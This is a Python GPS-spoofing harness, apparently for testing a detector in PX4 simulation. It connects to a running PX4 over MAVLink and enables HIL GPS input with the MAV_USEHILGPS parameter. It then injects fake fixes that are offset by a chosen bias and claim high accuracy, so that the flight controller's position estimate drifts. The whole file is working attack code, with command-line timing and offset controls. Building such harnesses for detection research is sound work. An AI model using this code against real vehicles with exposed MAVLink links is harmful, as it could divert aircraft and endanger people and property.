#!/usr/bin/env python3
"""GPS spoofing harness: inject a false GPS fix into a running PX4.

How the attack works (no PX4 changes needed):
  * PX4 is told to accept injected GPS with the parameter MAV_USEHILGPS=1.
  * We then stream HIL_GPS messages at ~10 Hz. Each one is PX4's OWN current
    position (read back from GLOBAL_POSITION_INT) plus an attacker NED bias.
  * The spoofed fix reports a very tight accuracy (eph/epv = 0.3 m), so PX4's
    GPS blending trusts it over the real ~0.9 m Gazebo GPS and the fused
    position the EKF uses drifts by our bias. The real GPS is never disabled.

The spoofer runs on its OWN MAVLink link (the GCS port, 14550) in a background
thread, so it is completely independent of the flight script's MAVSDK connection
(14540). A flight script uses it like this:

    from gps_spoof import GpsSpoofer
    spoof = GpsSpoofer()
    spoof.start()                 # sets MAV_USEHILGPS=1, begins the send loop
    spoof.set_bias(north=10, east=0)   # push the fix 10 m north; 0,0 = harmless
    ...
    spoof.stop()                  # clears the bias and MAV_USEHILGPS=0

Or run it standalone against an already-flying PX4, supplying the offset and how
long it stays (start the flight first, then in another terminal):

    python gps_spoof.py --north 20 --duration 20            # 20 m north for 20 s
    python gps_spoof.py --north 20 --east -10 --duration 30 --delay 15
                                                            # wait 15 s, then 30 s of bias

Requires pymavlink (MAVSDK cannot send HIL_GPS).
"""

import argparse
import json
import math
import os
import struct
import threading
import time

from pymavlink import mavutil

EARTH_RADIUS = 6378137.0        # m, WGS-84, for the metres -> degrees bias
MAVLINK_URL = "udpin:0.0.0.0:14550"   # PX4 SITL's GCS link (separate from 14540)
RATE_HZ = 10.0                  # HIL_GPS send rate
EPH_M = 0.3                     # claimed horizontal accuracy (tight, so PX4 trusts it)
EPV_M = 0.3                     # claimed vertical accuracy
SATELLITES = 16

# Default sidecar file: records each bias change against PX4 boot time so the plot
# can draw the TRUE attack window next to when the detector fired. Lives next to this
# script (same dir as plot_run.py), overwritten each run.
DEFAULT_EVENTS_PATH = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                   "gps_spoof_last.json")


def _int_as_float_bits(value):
    """PX4's PARAM_SET carries an int param as the float with the same bits.

    Sending a plain numeric float silently fails to set an int parameter such as
    MAV_USEHILGPS, so we reinterpret the int32's bit pattern as a float.
    """
    return struct.unpack("<f", struct.pack("<i", int(value)))[0]


class GpsSpoofer:
    def __init__(self, url=MAVLINK_URL, rate_hz=RATE_HZ, events_path=None):
        self.url = url
        self.rate_hz = float(rate_hz)
        self.bias = (0.0, 0.0, 0.0)     # (north, east, down) metres added to the true fix
        self.master = None
        self.thread = None
        self.running = False
        self.lock = threading.Lock()
        # Attack-window recording: when events_path is set, every bias change is logged
        # with the latest PX4 boot time (time_boot_ms) so the plot can align it to the
        # ULog timeline. last_boot_ms is refreshed from each GLOBAL_POSITION_INT.
        self.events_path = events_path
        self.events = []
        self.last_boot_ms = None

    # -- lifecycle -----------------------------------------------------------
    def start(self):
        """Connect, enable HIL_GPS on PX4, and start the background send loop."""
        self.master = mavutil.mavlink_connection(self.url)
        print("spoofer: waiting for PX4 heartbeat...")
        
        self.master.wait_heartbeat()
        print(f"Received Hearbeat from {self.master.target_system} component {self.master.target_component}")
        # PX4 only accepts HIL_GPS from a source whose system id matches its own.
        self.master.mav.srcSystem = self.master.target_system
        self.master.mav.srcComponent = mavutil.mavlink.MAV_COMP_ID_ONBOARD_COMPUTER

        self._request_global_position()
        self._set_param_int("MAV_USEHILGPS", 1)

        self.running = True
        self.thread = threading.Thread(target=self._send_loop, daemon=True)
        self.thread.start()

        if self.events_path is not None:
            # Make sure we have a PX4 boot time before any bias change, so the recorded
            # attack window aligns to the ULog. Wait briefly for the first position.
            deadline = time.time() + 3.0
            while self.last_boot_ms is None and time.time() < deadline:
                time.sleep(0.05)
            if self.last_boot_ms is None:
                print("spoofer: WARNING no position yet; attack-window times may be missing")

        print("spoofer: running (bias 0,0 until set)")

    def stop(self):
        """Stop injecting and restore MAV_USEHILGPS to 0."""
        self.set_bias(0.0, 0.0, 0.0)
        self.running = False
        if self.thread is not None:
            self.thread.join(timeout=2.0)
        if self.master is not None:
            try:
                self._set_param_int("MAV_USEHILGPS", 0)
            finally:
                self.master.close()
        print("spoofer: stopped")

    # -- command -------------------------------------------------------------
    def set_bias(self, north, east, down=0.0):
        """Set the NED offset (metres) added to every spoofed fix. 0,0,0 = harmless."""
        with self.lock:
            self.bias = (float(north), float(east), float(down))
            boot_ms = self.last_boot_ms
        self._record_event(north, east, down, boot_ms)

    def _record_event(self, north, east, down, boot_ms):
        """Append a bias change to the sidecar (if enabled) and rewrite the file.
        t_boot_us shares the ULog clock, so the plot can place the window exactly."""
        if self.events_path is None:
            return
        self.events.append({
            "t_boot_us": None if boot_ms is None else int(boot_ms) * 1000,
            "wall": time.time(),
            "north": float(north), "east": float(east), "down": float(down),
        })
        try:
            with open(self.events_path, "w") as f:
                json.dump({"events": self.events}, f, indent=2)
        except OSError as e:
            print(f"spoofer: could not write events file {self.events_path}: {e}")

    # -- internals -----------------------------------------------------------
    def _request_global_position(self):
        """Ask PX4 to stream GLOBAL_POSITION_INT (the true position we offset)."""
        self.master.mav.command_long_send(
            self.master.target_system, self.master.target_component,
            mavutil.mavlink.MAV_CMD_SET_MESSAGE_INTERVAL, 0,
            mavutil.mavlink.MAVLINK_MSG_ID_GLOBAL_POSITION_INT,
            int(1e6 / self.rate_hz), 0, 0, 0, 0, 0,
        )

    def _set_param_int(self, name, value):
        self.master.mav.param_set_send(
            self.master.target_system, self.master.target_component,
            name.encode("utf-8"), _int_as_float_bits(value),
            mavutil.mavlink.MAV_PARAM_TYPE_INT32,
        )

    def _send_hil_gps(self, lat, lon, alt, vn, ve, vd):
        speed = math.hypot(vn, ve)
        cog_cdeg = int(math.degrees(math.atan2(ve, vn)) % 360 * 100)
        self.master.mav.hil_gps_send(
            int(time.time() * 1e6),   # time_usec
            3,                        # fix_type: 3 = 3D fix
            int(lat * 1e7), int(lon * 1e7), int(alt * 1e3),
            int(EPH_M * 1e2), int(EPV_M * 1e2),
            int(speed * 1e2), int(vn * 1e2), int(ve * 1e2), int(vd * 1e2),
            cog_cdeg, SATELLITES,
        )

    def _send_loop(self):
        """Every tick, grab the FRESHEST position and send one HIL_GPS at a fixed rate.

        We must not tie the send rate to pulling one message per tick: PX4 floods
        this link far faster than our rate, so the UDP buffer backs up and the fix
        we read goes seconds stale (which stalls the stream and drags the EKF). So
        each tick we drain the whole backlog, keep only the newest position, and
        always emit one HIL_GPS -- even on a tick with no new fix.
        """
        period = 1.0 / self.rate_hz
        msg = None
        while self.running:
            while True:
                m = self.master.recv_match(blocking=False)
                if m is None:
                    break
                if m.get_type() == "GLOBAL_POSITION_INT":
                    msg = m
            if msg is not None:
                true_lat = msg.lat * 1e-7
                true_lon = msg.lon * 1e-7
                true_alt = msg.alt * 1e-3
                vn, ve, vd = msg.vx * 1e-2, msg.vy * 1e-2, msg.vz * 1e-2
                with self.lock:
                    north, east, down = self.bias
                    self.last_boot_ms = msg.time_boot_ms
                # metres of bias -> degrees of latitude / longitude
                dlat = math.degrees(north / EARTH_RADIUS)
                dlon = math.degrees(east / (EARTH_RADIUS * math.cos(math.radians(true_lat))))
                self._send_hil_gps(true_lat + dlat, true_lon + dlon,
                                   true_alt - down, vn, ve, vd)
            time.sleep(period)


def _parse_args():
    p = argparse.ArgumentParser(
        description="Inject a GPS spoof (constant NED bias) into an ALREADY-running "
                    "PX4 for a fixed duration, then clear it.",
        epilog="example: python gps_spoof.py --north 20 --duration 20 --delay 10",
    )
    p.add_argument("--north", type=float, default=0.0, help="north offset (m)")
    p.add_argument("--east", type=float, default=0.0, help="east offset (m)")
    p.add_argument("--down", type=float, default=0.0, help="down offset (m, +down = push lower)")
    p.add_argument("--duration", type=float, default=20.0,
                   help="seconds the bias stays applied (default 20)")
    p.add_argument("--delay", type=float, default=0.0,
                   help="seconds to hold clean (bias 0) after connect before the attack "
                        "begins, to line the window up with a flight phase (default 0)")
    p.add_argument("--rate", type=float, default=RATE_HZ,
                   help=f"HIL_GPS send rate in Hz (default {RATE_HZ:g})")
    p.add_argument("--events", default=DEFAULT_EVENTS_PATH,
                   help="sidecar file recording the attack window for the plot "
                        f"(default {DEFAULT_EVENTS_PATH}); pass '' to disable")
    return p.parse_args()


if __name__ == "__main__":
    args = _parse_args()
    spoof = GpsSpoofer(rate_hz=args.rate, events_path=(args.events or None))
    spoof.start()
    try:
        if args.delay > 0:
            print(f"spoofer: holding clean (bias 0) for {args.delay:g} s before the attack...")
            time.sleep(args.delay)
        print(f"spoofer: applying bias N={args.north:g} E={args.east:g} D={args.down:g} m "
              f"for {args.duration:g} s...")
        spoof.set_bias(north=args.north, east=args.east, down=args.down)
        time.sleep(args.duration)
        print("spoofer: attack window elapsed; clearing bias")
    except KeyboardInterrupt:
        print("\nspoofer: interrupted; clearing bias")
    finally:
        spoof.stop()
